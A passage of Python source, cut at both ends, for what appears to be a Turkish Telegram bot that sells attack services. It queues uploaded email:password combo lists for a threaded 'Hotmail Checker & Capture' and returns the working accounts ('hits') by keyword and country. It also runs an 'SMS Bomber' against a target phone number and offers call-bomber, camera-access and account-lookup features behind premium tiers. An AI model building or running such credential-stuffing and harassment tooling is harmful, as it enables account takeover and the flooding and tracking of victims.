                                        f"🚀 **Hotmail Checker Çalışıyor**\n👤 {task.user_name}\n"
                                        f"📂 İlerleme: {processed}/{total} (%{int(processed/total*100)})\n"
                                        f"✅ Hit: {HOTMAIL_HIT} | ❌ Bad: {HOTMAIL_BAD}\n"
                                        f"🔐 2FA: {HOTMAIL_2FA} | ⚠️ Error: {HOTMAIL_ERROR}\n"
                                        f"⚙️ Thread: {task.thread_count} | ⚡️ CPM: {cpm}\n"
                                        f"{'⭐ Premium' if task.is_premium else '🆓 Free'}",
                                        task.chat_id, task.status_msg_id)
                            except: pass
            except: pass
            elapsed = int(time.time() - HOTMAIL_START_TIME)
            total = HOTMAIL_HIT + HOTMAIL_BAD + HOTMAIL_ERROR + HOTMAIL_2FA
            result_lines = [
                "✅ **Tarama Tamamlandı!**","━━━━━━━━━━━━━━━━━━━━━",
                f"📁 Dosya: hits_{task.user_id}.txt",f"📊 Toplam: {total}","",
                f"✅ HIT: {HOTMAIL_HIT}",f"🎁 Rewards Hits: {HOTMAIL_REWARDS}",
                f"🔐 2FA: {HOTMAIL_2FA}",f"❌ BAD: {HOTMAIL_BAD}",f"⚠️ ERROR: {HOTMAIL_ERROR}","",
                f"⏰ Süre: {elapsed} dk" if elapsed >= 60 else f"⏰ Süre: {elapsed} sn",
                f"⚡️ Ort. CPM: {int(total / (elapsed / 60)) if elapsed > 0 else 0}","",
                "🏷️ **KEYWORDS:**"]
            for kw, count in HOTMAIL_KEYWORD_HITS.items():
                pct = int((count / HOTMAIL_HIT) * 100) if HOTMAIL_HIT > 0 else 0
                result_lines.append(f"🎯 {kw}: {count} Hit (%{pct})")
            if not HOTMAIL_KEYWORD_HITS: result_lines.append("   ❌ Keyword eşleşmesi yok")
            result_lines.append(""); result_lines.append("🌍 **COUNTRIES:**")
            sorted_c = sorted(HOTMAIL_COUNTRY_HITS.items(), key=lambda x: x[1], reverse=True)[:10]
            for country, count in sorted_c:
                pct = int((count / HOTMAIL_HIT) * 100) if HOTMAIL_HIT > 0 else 0
                result_lines.append(f"{get_country_flag(country)} {country}: {count} Hit (%{pct})")
            if not sorted_c: result_lines.append("   ❌ Ülke bilgisi yok")
            result_lines.append(""); result_lines.append("📤 Sonuçlar gönderiliyor...")
            result_text = "\n".join(result_lines)
            try:
                if main_bot:
                    main_bot.edit_message_text(result_text, task.chat_id, task.status_msg_id)
                    hit_file = f"hits_{task.user_id}.txt"
                    if os.path.exists(hit_file) and os.path.getsize(hit_file) > 0:
                        with open(hit_file, "rb") as f:
                            main_bot.send_document(task.chat_id, f,
                                caption=f"✅ {HOTMAIL_HIT}x Hotmail Hit\n📊 Toplam Hit: {HOTMAIL_HIT}")
                        os.remove(hit_file)
            except: pass
            print(f"✅ TARAMA TAMAMLANDI | {task.user_name} | HIT: {HOTMAIL_HIT}")
            with HOTMAIL_QUEUE_LOCK: HOTMAIL_CURRENT_TASK = None
        except Exception as e:
            print(f"[QUEUE ERROR] {e}")
            with HOTMAIL_QUEUE_LOCK: HOTMAIL_CURRENT_TASK = None

def start_queue_processor():
    global HOTMAIL_QUEUE_RUNNING, HOTMAIL_QUEUE_THREAD
    if HOTMAIL_QUEUE_RUNNING: return
    HOTMAIL_QUEUE_RUNNING = True
    HOTMAIL_QUEUE_THREAD = threading.Thread(target=process_hotmail_queue, daemon=True)
    HOTMAIL_QUEUE_THREAD.start()

def add_to_queue(task):
    with HOTMAIL_QUEUE_LOCK:
        position = HOTMAIL_QUEUE.qsize() + 1
        if HOTMAIL_CURRENT_TASK: position += 1
        task.queue_position = position
        HOTMAIL_QUEUE.put(task)
        try:
            if main_bot:
                is_prem = task.is_premium
                limit_text = f"{PREMIUM_CHECK_LIMIT}" if is_prem else f"{FREE_CHECK_LIMIT}"
                main_bot.send_message(task.chat_id,
                    f"🚀 **Hotmail taraması sıraya alınıyor...**\n"
                    f"⏳ **Sıra Numaranız:** {position}\n"
                    f"⚠️ **Sebep:** {'⭐ Premium kullanıcı (Sınırsız)' if is_prem else f'🆓 Free kullanıcı ({FREE_CHECK_LIMIT} satır limit)'}\n"
                    f"📊 **Limit:** {limit_text} satır\n"
                    f"🔖 **Keyword Limit:** {get_keyword_limit_text(task.user_id)}")
        except: pass

def _process_hotmail_file(msg, bot_instance):
    uid = msg.from_user.id
    if not msg.document:
        bot_instance.reply_to(msg, "❌ Lütfen geçerli bir dosya gönderin!"); return
    try:
        file_info = bot_instance.get_file(msg.document.file_id)
        downloaded = bot_instance.download_file(file_info.file_path)
        combo_text = downloaded.decode("utf-8", errors="ignore")
        combo_list = [l.strip() for l in combo_text.splitlines() if l.strip() and ":" in l.strip()]
        if not combo_list:
            bot_instance.reply_to(msg, "❌ Dosyada geçerli combo bulunamadı!"); return
        is_prem = is_premium(uid)
        max_lines = PREMIUM_CHECK_LIMIT if is_prem else FREE_CHECK_LIMIT
        if len(combo_list) > max_lines:
            bot_instance.reply_to(msg,
                f"⚠️ **Dosya çok büyük!**\n📂 Dosyada {len(combo_list)} satır var.\n"
                f"📌 {'⭐ Premium' if is_prem else '🆓 Free'} limit: {max_lines} satır")
            return
        m = bot_instance.reply_to(msg, f"✅ **{len(combo_list)}** satır bulundu.\n"
            f"⚙️ Thread sayısını girin (10-100):\nVarsayılan: 10")
        register_step(bot_instance, m, lambda m: _start_hotmail_scan_queue(m, combo_list, bot_instance))
    except Exception as e:
        bot_instance.reply_to(msg, f"❌ Dosya okunamadı: {e}")

def _start_hotmail_scan_queue(msg, combo_list, bot_instance):
    uid = msg.from_user.id
    global HOTMAIL_THREADS
    try:
        thread_count = int(msg.text.strip())
        if thread_count < 1: thread_count = 10
        elif thread_count > 100: thread_count = 100
    except: thread_count = 10
    HOTMAIL_THREADS = thread_count
    is_prem = is_premium(uid)
    user_name = get_user_name(uid)
    keywords = get_user_keywords(uid)
    start_queue_processor()
    status_msg = bot_instance.reply_to(msg,
        f"⏳ **Dosyanız sıraya alınıyor...**\n👤 {user_name}\n📂 {len(combo_list)} satır\n"
        f"⚙️ Thread: {thread_count}\n{'⭐ Premium' if is_prem else '🆓 Free'}\n"
        f"🔖 Keywordler: {', '.join(keywords)}")
    task = HotmailTask(user_id=uid, user_name=user_name, combo_list=combo_list,
                       thread_count=thread_count, status_msg_id=status_msg.message_id,
                       chat_id=msg.chat.id, is_premium=is_prem, keywords=keywords)
    add_to_queue(task)

def get_queue_status_text(user_id=None):
    with HOTMAIL_QUEUE_LOCK:
        lines = ["⏳ **BEKLEYEN SIRALAR (QUEUE)**","━━━━━━━━━━━━━━━━━━━━━"]
        if HOTMAIL_CURRENT_TASK:
            task = HOTMAIL_CURRENT_TASK
            prem = "⭐ PREMIUM" if task.get("is_premium") else "🆓 FREE"
            lines.append(f"  🔄 **[HOTMAIL] [{prem}] {task.get('user_name')} | İşleniyor ({len(task.get('combo_list', []))} satır)**")
        else: lines.append("  ⏸️ Şu an işlem yok")
        queue_list = list(HOTMAIL_QUEUE.queue)
        if queue_list:
            lines.append(""); lines.append(f"  📊 **Sırada Bekleyenler ({len(queue_list)})**"); lines.append("")
            for i, task in enumerate(queue_list, 1):
                prem = "⭐ PREMIUM" if task.is_premium else "🆓 FREE"
                lines.append(f"  {i}. **[HOTMAIL] [{prem}] {task.user_name} | ⏳ Sırada ({len(task.combo_list)} satır)**")
        else: lines.append("  📭 Sırada bekleyen yok")
        lines.append(""); lines.append("👨‍💻 @dijitaliz")
        return "\n".join(lines)

# ══════════════════════════════════════════════════════════════
#  HANDLERS
# ══════════════════════════════════════════════════════════════
main_bot = None

def register_handlers(bot_instance):
    global main_bot
    main_bot = bot_instance

    @bot_instance.message_handler(commands=["start"])
    def cmd_start(msg):
        uid = msg.from_user.id
        if not security_chat_ok(msg):
            try:
                bot_instance.reply_to(msg, security_block_msg("private"))
            except Exception:
                pass
            return
        ok, wait, why = security_rate(uid, "msg")
        if not ok:
            try:
                bot_instance.reply_to(msg, security_block_msg(why, wait))
            except Exception:
                pass
            return
        if enforce_ban(uid):
            bot_instance.reply_to(msg, ban_block_message(uid), parse_mode="HTML")
            return
        if enforce_maintenance(uid):
            bot_instance.reply_to(msg, maintenance_message(), parse_mode="HTML")
            return
        try:
            parts = (msg.text or "").strip().split(maxsplit=1)
            conn = sqlite3.connect(DB_PATH)
            c = conn.cursor()
            c.execute("SELECT user_id FROM users WHERE user_id=?", (uid,))
            already = c.fetchone()
            conn.close()
            add_user(uid, msg.from_user.username or "", msg.from_user.first_name or "")
            if (not already) and len(parts) > 1 and parts[1].startswith("ref_"):
                payload = parts[1][4:]  # after ref_
                # ref_log_123 / ref_sx_123 / ref_sms_123 / ref_123 (eski)
                service = "log"
                inviter_s = payload
                if payload.startswith("log_"):
                    service, inviter_s = "log", payload[4:]
                elif payload.startswith("sx_"):
                    service, inviter_s = "sx", payload[3:]
                elif payload.startswith("sms_"):
                    service, inviter_s = "sms", payload[4:]
                if inviter_s.isdigit():
                    inviter_id = int(inviter_s)
                    if inviter_id != uid:
                        process_referral(uid, inviter_id, service, bot_instance)
        except Exception as e:
            print(f"[START REF] {e}")
            try:
                add_user(uid, msg.from_user.username or "", msg.from_user.first_name or "")
            except Exception:
                pass
        if not is_verified(uid):
            bot_instance.reply_to(
                msg,
                captcha_required_message(uid),
                reply_markup=captcha_kb(),
                parse_mode="HTML"
            )
            return
        # dil daha once secildiyse ana menu
        try:
            cur_lang = db_get(uid, "language") or ""
        except Exception:
            cur_lang = ""
        if cur_lang in ("tr", "en", "ar"):
            name = html.escape(msg.from_user.first_name or "User")
            status = "⭐ PREMIUM" if is_premium(uid) else "🆓 Ücretsiz"
            bot_instance.reply_to(
                msg,
                s(uid, "welcome", name=name, status=status),
                parse_mode="HTML",
                reply_markup=main_kb(uid),
            )
            return
        mk = InlineKeyboardMarkup(row_width=3)
        mk.add(_btn("Turkce", "lang_tr", icon="turkey"), _btn("English", "lang_en", icon="internet"), _btn("العربية", "lang_ar", icon="internet"))
        bot_instance.reply_to(msg, s(uid, "lang_pick"), reply_markup=mk)

    @bot_instance.message_handler(commands=["premium"])
    def cmd_premium(msg):
        uid = msg.from_user.id
        if enforce_ban(uid):
            bot_instance.reply_to(msg, ban_block_message(uid), parse_mode="HTML"); return
        if is_premium(uid):
            bot_instance.reply_to(msg, s(uid, "already_premium")); return
        txt = (f"{s(uid,'premium_title')}\n━━━━━━━━━━━━━━━━━━━━━\n"
               f"{s(uid,'premium_price_txt',price=PREMIUM_PRICE)}\n"
               f"{s(uid,'premium_dur')}\n{s(uid,'premium_features')}")
        bot_instance.reply_to(msg, txt, reply_markup=premium_kb(uid))

    @bot_instance.message_handler(commands=["hotmail"])
    def cmd_hotmail(msg):
        uid = msg.from_user.id
        if enforce_ban(uid):
            bot_instance.reply_to(msg, ban_block_message(uid), parse_mode="HTML"); return
        user_name = get_user_name(uid); keywords = get_user_keywords(uid)
        limit_text = get_keyword_limit_text(uid); is_prem = is_premium(uid)
        capture_left = get_capture_limit_text(uid)
        bot_instance.reply_to(msg,
            f"📧 **HOTMAIL CHECKER & CAPTURE**\n━━━━━━━━━━━━━━━━━━━━━\n"
            f"👤 Kullanıcı: {user_name}\n🔖 Keyword: {', '.join(keywords)}\n"
            f"📊 Keyword Limit: {limit_text}\n"
            f"📧 Hotmail: {'⭐ Premium (Sınırsız)' if is_prem else f'🆓 Free ({FREE_CHECK_LIMIT} satır)'}\n"
            f"📸 Capture: {'⭐ Premium (Sınırsız)' if is_prem else f'🆓 Free ({capture_left} kaldı)'}\n"
            f"📌 Aşağıdaki menüden işlem yapın:",
            reply_markup=hotmail_keyboard(uid))

    @bot_instance.message_handler(commands=["queue","sıra"])
    def cmd_queue_status(msg):
        bot_instance.reply_to(msg, get_queue_status_text(msg.from_user.id))

    @bot_instance.message_handler(commands=["profil"])
    def cmd_profile(msg):
        _show_profile(msg.chat.id, msg.from_user.id, bot_instance)

    @bot_instance.message_handler(commands=["istatistik"])
    def cmd_stats_detailed(msg):
        uid = msg.from_user.id
        if enforce_ban(uid):
            bot_instance.reply_to(msg, ban_block_message(uid), parse_mode="HTML"); return
        tu, prem_pu, osint_pu, tc, tch = get_bot_stats()
        bot_instance.reply_to(msg,
            f"📊 **SİSTEM İSTATİSTİKLERİ**\n━━━━━━━━━━━━━━━━━━━━━\n"
            f"👥 Toplam Kullanıcı: {tu}\n📧 Hotmail Premium: {prem_pu or 0}\n"
            f"🌍 OSINT Premium: {osint_pu or 0}\n📦 Toplam Combo: {tc or 0}\n"
            f"🔍 Toplam Sorgu: {tch or 0}\n👨‍💻 @dijitaliz")

    @bot_instance.message_handler(commands=["tgid","telegramid","tgsorgu"])
    def cmd_tgid(msg):
        uid = msg.from_user.id
        add_user(uid, msg.from_user.username or "", msg.from_user.first_name or "")
        if enforce_ban(uid):
            bot_instance.reply_to(msg, ban_block_message(uid), parse_mode="HTML"); return
        free_left = max(0, TGID_FREE_LIMIT - tgid_get_free_used(uid))
        balance = tgid_get_balance(uid)
        if uid == ADMIN_ID: durum = "👑 Admin — Sınırsız"
        elif is_premium(uid): durum = "⭐ Premium — Sınırsız"
        else: durum = f"🆓 Free: {free_left}/{TGID_FREE_LIMIT}  |  💰 Bakiye: {balance}"
        txt = (f"🆔 <b>TELEGRAM ID SORGU</b>\n━━━━━━━━━━━━━━━━━━━━━\n📊 {durum}\n\n"
               f"🔍 Telegram kullanıcı adı <b>veya</b> sayısal ID'yi sorgula.\n\n"
               f"<b>Desteklenen:</b>\n• 👤 Kullanıcı (username veya ID)\n• 👥 Grup\n• 📢 Kanal\n\n"
               f"<b>Rapor:</b> 📄 TXT dosyası olarak gelir.")
        bot_instance.reply_to(msg, txt, reply_markup=tgid_kb(uid), parse_mode="HTML")

    @bot_instance.message_handler(commands=["exif","foto","meta"])
    def cmd_exif(msg):
        uid = msg.from_user.id
        add_user(uid, msg.from_user.username or "", msg.from_user.first_name or "")
        if enforce_ban(uid):
            bot_instance.reply_to(msg, ban_block_message(uid), parse_mode="HTML"); return
        bot_instance.reply_to(msg,
            "📸 <b>EXIF Metadata Okuyucu</b>\n" + "━" * 28 + "\n"
            "Analiz etmek istediğin fotoğrafı gönder.\n"
            "📋 <b>Okunacak Bilgiler:</b>\n"
            "• 📱 Cihaz markası ve modeli\n• 📅 Çekim tarihi ve saati\n"
            "• 📐 Çözünürlük ve teknik parametreler\n• 🎯 ISO, diyafram, obtüratör, odak\n"
            "• ⚡ Flaş durumu ve lens bilgisi\n• 📍 GPS koordinatları (varsa)\n"
            "• 🗺 Google Maps linki (varsa)\n• ⛰ Rakım ve GPS zamanı\n"
            "<i>⚠️ Sosyal medyadan indirilmiş fotoğraflarda EXIF silinmiş olabilir.</i>",
            parse_mode="HTML")

    @bot_instance.message_handler(commands=["sarki","muzik","music","song"])
    def cmd_music(msg):
        _process_music(msg, bot_instance)

    @bot_instance.message_handler(commands=["addbot"])
    def cmd_addbot(msg):
        uid = msg.from_user.id
        if enforce_ban(uid):
            bot_instance.reply_to(msg, ban_block_message(uid), parse_mode="HTML"); return
        parts = msg.text.split(maxsplit=1)
        if len(parts) < 2:
            USER_STATES[uid] = {"action": "addbot"}
            bot_instance.reply_to(
                msg,
                "🤖 <b>Bot Ekle</b>\nToken'ı gönder:\n<code>123456:AAHxxxx</code>",
                parse_mode="HTML"
            )
            return
        _process_addbot(msg, bot_instance)

    @bot_instance.message_handler(commands=["video"])
    def cmd_video(msg):
        uid = msg.from_user.id
        if enforce_ban(uid):
            bot_instance.reply_to(msg, ban_block_message(uid), parse_mode="HTML"); return
        m = bot_instance.reply_to(msg, s(uid, "video_ask"))
        register_step(bot_instance, m, lambda m: _process_video(m, bot_instance))

    @bot_instance.message_handler(commands=["smsbomb","sms"])
    def cmd_smsbomb(msg):
        uid = msg.from_user.id
        if enforce_ban(uid):
            bot_instance.reply_to(msg, ban_block_message(uid), parse_mode="HTML"); return
        with _SMS_LOCK:
            if uid in _SMS_SESSIONS and _SMS_SESSIONS[uid].get("running"):
                sess = _SMS_SESSIONS[uid]
                bot_instance.reply_to(msg,
                    f"⚠️ <b>Aktif Bombardıman Var!</b>\n📱 Hedef: <code>{sess['target']}</code>\n"
                    f"📊 Gönderilen: <b>{sess['count']}</b>\n⚙️ Mod: <b>{sess.get('mode','—').upper()}</b>\n"
                    f"🛑 Önce durdurun: /smsstop")
                return
        m = bot_instance.reply_to(msg,
            "💣 <b>SMS Bomber</b>\n📱 Hedef numarayı girin (10 haneli, başında 0 olmadan):\nÖrnek: <code>5306524123</code>")
        register_step(bot_instance, m, lambda m: _sms_step1_number(m, bot_instance))

    @bot_instance.message_handler(commands=["smsstop"])
    def cmd_smsstop(msg):
        uid = msg.from_user.id
        with _SMS_LOCK:
            if uid not in _SMS_SESSIONS or not _SMS_SESSIONS[uid].get("running"):
                bot_instance.reply_to(msg, "❌ Aktif SMS bombardımanı bulunamadı."); return
            sess = _SMS_SESSIONS[uid]; sess["event"].set(); sess["running"] = False
            bot_instance.reply_to(msg,
                f"🛑 <b>SMS Bomber Durduruldu</b>\n"
                f"📱 Hedef: <code>{sess['target']}</code>\n"
                f"✅ Başarılı: <b>{sess.get('count', 0)}</b>\n"
                f"❌ Başarısız: <b>{sess.get('fail', 0)}</b>")

    @bot_instance.message_handler(commands=["smsstatus"])
    def cmd_smsstatus(msg):
        uid = msg.from_user.id
        with _SMS_LOCK:
            if uid not in _SMS_SESSIONS:
                bot_instance.reply_to(msg, "📊 Hiç SMS bombardımanı başlatılmadı."); return
            sess = dict(_SMS_SESSIONS[uid])
            status = "🟢 Aktif" if sess.get("running") else "🔴 Durdu"
            bot_instance.reply_to(msg,
                f"📊 <b>SMS Bomber Durumu</b>\n"
                f"📱 Hedef: <code>{sess['target']}</code>\n"
                f"📌 Durum: <b>{status}</b>\n"
                f"⚙️ Mod: <b>{str(sess.get('mode', '—')).upper()}</b>\n"
                f"✅ Başarılı: <b>{sess.get('count', 0)}</b>\n"
                f"❌ Başarısız: <b>{sess.get('fail', 0)}</b>\n"
                f"🟢 Son OK: <code>{sess.get('last_ok') or '—'}</code>\n"
                f"🔴 Son Fail: <code>{sess.get('last_fail') or '—'}</code>\n"
                f"🕐 Başlangıç: {sess.get('start_time', '—')}\n"
                f"🔌 Servis: {sess.get('services', 0)}")

    @bot_instance.message_handler(commands=["status"])
    def cmd_status(msg):
        uid = msg.from_user.id
        if uid != ADMIN_ID:
            bot_instance.reply_to(msg, "⛔ Admin only.")
            return
        bot_instance.reply_to(msg, bot_status_text(), parse_mode="HTML")

    @bot_instance.message_handler(commands=["bakim"])
    def cmd_bakim(msg):
        uid = msg.from_user.id
        if uid != ADMIN_ID:
            bot_instance.reply_to(msg, "⛔ Admin only.")
            return
        parts = (msg.text or "").split()
        arg = parts[1].lower() if len(parts) > 1 else ""
        if arg in ("ac", "on", "1", "aç"):
            set_maintenance(True)
            bot_instance.reply_to(msg, "🛠️ Bakım modu AÇIK")
        elif arg in ("kapat", "off", "0"):
            set_maintenance(False)
            bot_instance.reply_to(msg, "✅ Bakım modu KAPALI")
        else:
            st = "AÇIK" if is_maintenance() else "KAPALI"
            bot_instance.reply_to(msg, f"🛠️ Bakım: <b>{st}</b>\nKod: /bakim ac | /bakim kapat", parse_mode="HTML")

    @bot_instance.message_handler(commands=["admin"])
    def cmd_admin(msg):
        uid = msg.from_user.id
        if uid != ADMIN_ID:
            bot_instance.reply_to(msg, s(uid, "admin_only")); return
        mk = InlineKeyboardMarkup(row_width=2)
        mk.add(_sep("SİSTEM"))
        mk.add(
            _btn("Bot İstatistik", "adm_stats", "primary", icon="stats"),
            _btn("Bot Durumu", "adm_status", "primary", icon="search"),
        )
        mk.add(
            _btn("Bakım Aç/Kapat", "adm_maint", "danger", icon="search"),
            _btn("Hata Özeti", "adm_errors", "danger", icon="search"),
        )
        mk.add(_sep("PREMIUM"))
        mk.add(
            _btn("Premium Kullanıcılar", "adm_prem_users", "success", icon="premium"),
            _btn("Premium Log", "adm_prem_log", "primary", icon="premium"),
        )
        mk.add(
            _btn("Premium Ver", "adm_give_premium", "success", icon="premium"),
            _btn("Premium Kaldır", "adm_remove", "danger", icon="premium"),
        )
        mk.add(
            _btn("SearchX Premium Ver", "adm_lmnx_give", "success", icon="premium"),
            _btn("LOG Premium Ver", "adm_log_give", "success", icon="premium"),
        )
        mk.add(
            _btn("SMS Premium Ver", "adm_sms_give", "success", icon="premium"),
            _btn("Kamera Üyelik Ver", "adm_camera_give", "success", icon="camera"),
            _btn("Call Bomber Uyelik Ver", "adm_callbomber_give", "success", icon="sms"),
        )
        mk.add(_sep("BAKİYE"))
        mk.add(
            _btn("TR Hak Ver", "adm_turkey_give", "success", icon="search"),
            _btn("TR Hak Al", "adm_turkey_take", "danger", icon="search"),
        )
        mk.add(
            _btn("Combo Hak Ver", "adm_combo_give", "success", icon="combo"),
            _btn("Combo Hak Al", "adm_combo_take", "danger", icon="combo"),
        )
        mk.add(
            _btn("Vesika Hak Ver", "adm_vesika_give", "success", icon="id"),
            _btn("Vesika Hak Al", "adm_vesika_take", "danger", icon="id"),
        )
        mk.add(_sep("YÖNETİM"))
        mk.add(
            _btn("Banla", "adm_ban", "danger", icon="ban"),
            _btn("Ban Kaldır", "adm_unban", "success", icon="ban"),
        )
        mk.add(
            _btn("Yasaklı Listesi", "adm_banned", "primary", icon="ban"),
            _btn("Duyuru", "adm_announce", "success", icon="search"),
        )
        mk.add(
            _btn("Bot Listesi", "adm_listbots", "primary", icon="search"),
            _btn("Hotmail Log", "adm_hotmail_log", "primary", icon="hotmail"),
        )
        bot_instance.reply_to(msg, "👑 <b>ADMIN PANELİ</b>\n━━━━ 🕵🏻 Cyber Search ━━━━", reply_markup=mk, parse_mode="HTML")

    @bot_instance.message_handler(content_types=["photo","document"])
    def handle_photo_exif(msg):
        uid = msg.from_user.id
        if enforce_ban(uid):
            bot_instance.reply_to(msg, ban_block_message(uid), parse_mode="HTML")
            return
        add_user(uid, msg.from_user.username or "", msg.from_user.first_name or "")

        # ── PHP → Python ──
        state = USER_STATES.get(uid, {})
        if msg.content_type == "document":
            doc = msg.document
            fname = (doc.file_name or "").lower()
            is_php = fname.endswith(".php") or (doc.mime_type or "") in (
                "application/x-php", "text/x-php", "application/php", "text/php"
            )
            if state.get("action") == "php2py" or is_php:
                USER_STATES.pop(uid, None)
                _handle_php2py_document(msg, bot_instance)
                return

        caption = (msg.caption or "").strip().lower()
        exif_trigger = any(caption == t or caption.startswith(t + " ") for t in ("/exif","/meta","/foto","exif","meta"))
        if msg.content_type == "document":
            doc = msg.document
            if doc.mime_type not in ("image/jpeg","image/jpg","image/png","image/tiff","image/webp","image/heic"):
                if exif_trigger:
                    bot_instance.reply_to(msg, "❌ Bu dosya bir resim değil!\nDesteklenen: JPEG, PNG, TIFF, WEBP")
                return
            if caption != "" and not exif_trigger: return
        wait_msg = bot_instance.reply_to(msg, "🔍 Fotoğraf analiz ediliyor...")
        gecici = f"/tmp/exif_{uid}_{int(time.time())}.jpg"
        try:
            if msg.content_type == "photo":
                file_info = bot_instance.get_file(msg.photo[-1].file_id)
                dosya = bot_instance.download_file(file_info.file_path)
            else:
                file_info = bot_instance.get_file(msg.document.file_id)
                dosya = bot_instance.download_file(file_info.file_path)
            with open(gecici, "wb") as f: f.write(dosya)
            sonuc, hata = _exif_analiz(gecici)
            if hata:
                bot_instance.edit_message_text(hata, wait_msg.chat.id, wait_msg.message_id, parse_mode="HTML"); return
            mesaj = _exif_mesaj_olustur(sonuc)
            bot_instance.edit_message_text(mesaj, wait_msg.chat.id, wait_msg.message_id,
                                           parse_mode="HTML", disable_web_page_preview=False)
        except Exception as e:
            try:
                bot_instance.edit_message_text(f"❌ Beklenmeyen hata: <code>{e}</code>",
                                               wait_msg.chat.id, wait_msg.message_id, parse_mode="HTML")
            except: bot_instance.reply_to(msg, f"❌ Hata: {e}")
        finally:
            try: os.remove(gecici)
            except: pass

    MENU_KEYS = {
        "tr": {"combo":"📦 Combo Çek","tools":"🛠 Araçlar","stats":"📊 İstatistik",
               "profile":"👤 Profil","lb":"🏆 Lider Tablosu","api":"⚙️ API Değiştir","help":"❓ Yardım"},
        "en": {"combo":"📦 Combo Check","tools":"🛠 Tools","stats":"📊 Statistics",
               "profile":"👤 Profile","lb":"🏆 Leaderboard","api":"⚙️ Change API","help":"❓ Help"},
        "ar": {"combo":"📦 فحص كومبو","tools":"🛠 الأدوات","stats":"📊 الإحصائيات",
               "profile":"👤 الملف الشخصي","lb":"🏆 المتصدرون","api":"⚙️ تغيير API","help":"❓ مساعدة"},
    }

    @bot_instance.message_handler(func=lambda m: True, content_types=["text"])
    def handle_text(msg):
        uid = msg.from_user.id
        if not security_chat_ok(msg):
            try:
                bot_instance.reply_to(msg, security_block_msg("private"))
            except Exception:
                pass
            return
        # Ad Soyad wizard metin girişi
        st_as = USER_STATES.get(uid) or {}
        if st_as.get("action") == "adsoyad_wizard":
            if _handle_adsoyad_text(msg, bot_instance):
                return
        # Kamera token — rate/captcha öncesi (mesaj yutulmasın)
        st_cam = USER_STATES.get(uid) or {}
        if st_cam.get("action") == "camera_token":
            try:
                bot_instance.clear_step_handler_by_chat_id(msg.chat.id)
            except Exception:
                pass
            _process_camera_token(msg, bot_instance)
            return
        # Admin state'leri ban / rate'ten once
        st = security_get_state(uid)
        if st and uid == ADMIN_ID:
            action = st.get("action")
            if action == "adm_give_premium":
                USER_STATES.pop(uid, None)
                _admin_premium_select_user(msg, bot_instance)
                return
            if action == "adm_lmnx_give":
                USER_STATES.pop(uid, None)
                _admin_lmnx_give_user(msg, bot_instance)
                return
            if action == "adm_sx_give":
                days = st.get("days", 30)
                USER_STATES.pop(uid, None)
                _admin_sx_give_user(msg, bot_instance, days)
                return
            if action == "adm_log_give":
                USER_STATES.pop(uid, None)
                _admin_log_give_user(msg, bot_instance)
                return
            if action == "adm_sms_give":
                USER_STATES.pop(uid, None)
                _admin_sms_give_user(msg, bot_instance)
                return
            if action == "adm_camera_give":
                USER_STATES.pop(uid, None)
                _admin_camera_give_user(msg, bot_instance)
                return
            
            if action == "adm_mobius_give":
                USER_STATES.pop(uid, None)
                _admin_mobius_give(msg, bot_instance)
                return
            if action == "adm_mobius_take":
                USER_STATES.pop(uid, None)
                _admin_mobius_take(msg, bot_instance)
                return

            if action == "adm_vesika_give":
                USER_STATES.pop(uid, None)
                _admin_vesika_give(msg, bot_instance)
                return
            if action == "adm_vesika_take":
                USER_STATES.pop(uid, None)
                _admin_vesika_take(msg, bot_instance)
                return
            if action == "adm_turkey_give":
                USER_STATES.pop(uid, None)
                _admin_turkey_give(msg, bot_instance)
                return
            if action == "adm_turkey_take":
                USER_STATES.pop(uid, None)
                _admin_turkey_take(msg, bot_instance)
                return

            if action == "adm_combo_give":
                USER_STATES.pop(uid, None)
                _admin_combo_give(msg, bot_instance)
                return
            if action == "adm_combo_take":
                USER_STATES.pop(uid, None)
                _admin_combo_take(msg, bot_instance)
                return

            if action == "adm_aiimg_give":
                USER_STATES.pop(uid, None)
                _admin_aiimg_give(msg, bot_instance)
                return
            if action == "adm_aiimg_take":
                USER_STATES.pop(uid, None)
                _admin_aiimg_take(msg, bot_instance)
                return
            if action == "adm_accid_give":
                USER_STATES.pop(uid, None); _admin_tgid_give(msg, bot_instance); return
            if action == "adm_accid_take":
                USER_STATES.pop(uid, None); _admin_tgid_take(msg, bot_instance); return
            if action == "adm_remove":
                USER_STATES.pop(uid, None)
                _admin_remove(msg, bot_instance)
                return
            if action == "adm_ban":
                tid, tuname = _resolve_target((msg.text or "").strip())
                if not tid:
                    bot_instance.reply_to(msg, "❌ Kullanıcı bulunamadı! ID gir: <code>123456789</code>", parse_mode="HTML")
                    return
                USER_STATES[uid] = {"action": "adm_ban_reason", "tid": tid, "tuname": tuname or str(tid)}
                bot_instance.reply_to(
                    msg,
                    f"🚫 Hedef: <code>{tid}</code> @{tuname or '—'}\nBan sebebini yaz:",
                    parse_mode="HTML"
                )
                return
            if action == "adm_ban_reason":
                tid = st.get("tid")
                tuname = st.get("tuname") or str(tid)
                USER_STATES.pop(uid, None)
                reason = (msg.text or "").strip() or "Kural ihlali"
                ban_user(tid, reason)
                if is_banned(tid):
                    bot_instance.reply_to(
                        msg,
                        f"✅ <b>Banlandı</b>\n👤 @{tuname}\n🆔 <code>{tid}</code>\n📌 Sebep: {reason}",
                        parse_mode="HTML"
                    )
                    try:
                        bot_instance.send_message(
                            tid,
                            f"🚫 <b>YASAKLANDINIZ!</b>\n📌 Sebep: {reason}\n📞 İtiraz: @dijitaliz",
                            parse_mode="HTML"
                        )
                    except Exception:
                        pass
                else:
                    bot_instance.reply_to(msg, "❌ Ban yazılamadı (DB hatası).")
                return
            if action == "adm_unban":
                USER_STATES.pop(uid, None)
                _admin_unban(msg, bot_instance)
                return
            if action == "adm_announce":
                USER_STATES.pop(uid, None)
                _admin_announce(msg, bot_instance)
                return

        ok, wait, why = security_rate(uid, "msg")
        if not ok:
            try:
                bot_instance.reply_to(msg, security_block_msg(why, wait))
            except Exception:
                pass
            return
        # metin temizle
        try:
            if msg.text:
                msg.text = security_sanitize_text(msg.text)
        except Exception:
            pass

        # aktif adim varsa sorgu rate + cooldown (admin muaf)
        st_chk = security_get_state(uid)
        if st_chk and uid != ADMIN_ID:
            ok_q, wait_q, why_q = security_rate(uid, "query")
            if not ok_q:
                try:
                    bot_instance.reply_to(msg, security_block_msg(why_q, wait_q))
                except Exception:
                    pass
                return
            ok_c, wait_c = security_cooldown(uid)
            if not ok_c:
                try:
                    bot_instance.reply_to(msg, security_block_msg("cooldown", wait_c))
                except Exception:
                    pass
                return
            security_mark_query(uid)

        if enforce_ban(uid):
            bot_instance.reply_to(msg, ban_block_message(uid), parse_mode="HTML")
            return
        if not is_verified(uid):
            bot_instance.reply_to(
